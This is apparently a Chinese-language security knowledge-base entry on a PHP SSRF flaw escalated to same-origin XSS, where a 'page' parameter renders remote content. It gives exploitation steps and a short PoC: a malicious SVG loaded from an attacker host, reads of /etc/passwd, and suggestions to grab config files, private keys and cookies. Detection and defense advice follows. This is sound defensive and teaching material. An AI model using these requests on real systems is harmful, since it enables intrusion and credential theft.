---
id: web-generic-ssrf-url-fetch-render-remote-svg-xss-file-read
title: URL 抓取回显型 SSRF 转同源 XSS：page 参数把远程资源原样渲染，恶意 SVG 脚本在目标域执行；未禁 file:// 时同参数读本地文件
type: scenario
domain: web
path: web/generic/ssrf
technique: url-fetch-render-ssrf-to-xss
tags:
- ssrf
- xss
- svg
- content-fetch
- reflected-xss
- file-read
- php
- wrapper
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T15:58:13+08:00'
  notes: 已对照原文核对：page 参数抓取外部资源并显示内容（图 01 svg onload 弹框显示目标域）、file:///etc/passwd 本地文件读取（图 02）、dict 封装器报错信息与原文一致。
url: /docs/web/generic/ssrf/web-generic-ssrf-url-fetch-render-remote-svg-xss-file-read/
draft: false
kb_aliases:
- SSRF to XSS
- SSRF 转 XSS
- URL 参数抓取远程内容 XSS
- 抓取回显型 SSRF
- 远程 SVG XSS
- page 参数 SSRF
---

## 一句话结论

当页面的 URL 参数被服务端用来抓取远程资源并把内容原样输出/渲染到响应页面时，攻击者控制的远端 SVG（`<svg onload=...>`）会在目标域执行脚本——SSRF 升级为同源 XSS；同一参数若未限制协议，传 `file:///etc/passwd` 还能直接读出服务器本地文件。

## 原理

- 常见实现：`?page=<url>` 一类的「包含/预览」参数让服务端抓取给定 URL 的内容并输出到当前页面（file_get_contents / curl 后直接 echo）。如果输出未做 HTML 实体编码，抓回来的 HTML/SVG 会被浏览器当作目标域文档解析。
- SVG 是合法的 XML 文档，也可作为对象/图片加载；带 `onload` 事件的 SVG 在作为文档渲染时会执行脚本。脚本执行在目标源，可读 Cookie、发起同源请求、钓鱼——影响等同反射型 XSS。
- 抓取发生在服务端：目标是内网地址/云元数据时是 SSRF；目标改为 `file://` 时，PHP 的 file wrapper 若允许（file_get_contents 默认支持 file://）就会读本地文件并回显。
- 失败信号：用 `dict://` 探测时返回 `file_get_contents(): Unable to find the wrapper "dict"`，说明该 PHP 未启用 dict 封装器——可用各类 scheme 探测来枚举可用 wrapper（file/http/php 等）。

## 触发条件

- 存在由服务端抓取 URL 并回显/渲染的参数（page/url/preview/template 等）。
- 抓取结果未转义、页面无 CSP 阻止内联脚本/事件（XSS 条件）。
- 未限制目标协议（file:// 可读本地文件）和地址（可打内网）。
- 攻击者能在公网托管一个可返回 SVG/HTML 的 URL（或 data: 封装器可用）。
- 示例站点：`index.php?page=<url>` 形式的页面参数直接把外部资源内容展示到页面中。

## 利用步骤

1. 找 `?page=http://<attacker>/test` 这类参数，观察响应是否包含远端内容。
2. SSRF→XSS：在攻击者服务器放 `poc.svg`（内容如 `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>`），请求 `?page=http://attacker/poc.svg`；若弹框显示目标域，XSS 成立。
3. 本地文件：`?page=file:///etc/passwd` 看是否回显；再读 wp-config、`/proc/self/environ`、私钥等。
4. 若直接渲染 SVG 被拦截，可改返回 HTML（`<html><script>...`）或带 `<script>` 的 SVG；把 payload 换成窃取 Cookie/发起同源请求。

## PoC

```
GET /index.php?page=http://attacker/poc.svg HTTP/1.1
Host: <target>

poc.svg:
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>

GET /index.php?page=file:///etc/passwd HTTP/1.1
Host: <target>
```

## 变体与关联

- 变体：远程内容为 HTML 而非 SVG 时走普通 HTML 注入 XSS；参数指向内网地址即经典 SSRF；`php://filter/...` 读源码。
- 关联：[[web-generic-xss-wikiscrapper-url-fetch-render-reflected]]（MicroStrategy wikiScrapper 抓取外部网页原样渲染的同类反射 XSS）、[[web-generic-ssrf-microstrategy-shorturl-tinyurl-allowlist-echo]]（回显型 SSRF 并在目标域渲染钓鱼页）。
- 边界：输出经过 HTML 编码、内容仅作为文本/JSON 返回、CSP 严格、禁用 file wrapper 或 `allow_url_fopen` off（仅影响 http wrapper）时，相应影响不成立。

## 检测与防御

- 抓取外部内容只作为数据返回，不渲染 HTML；必须渲染时白名单文本化、HTML 编码或只允许纯文本。
- 限制协议（仅 http/https）与目标地址（禁私网/回环/元数据），禁止 file:// 等 wrapper。
- 设置严格 CSP（禁 inline script）；对响应做正确的 Content-Type 与内容安全处理。
- 检测：URL 参数出现 `file://`、`dict://`、内网 IP；请求日志里服务端抓取外部 SVG/HTML 并回显；页面响应中出现来自外部的 `<svg>`/`<script>`。
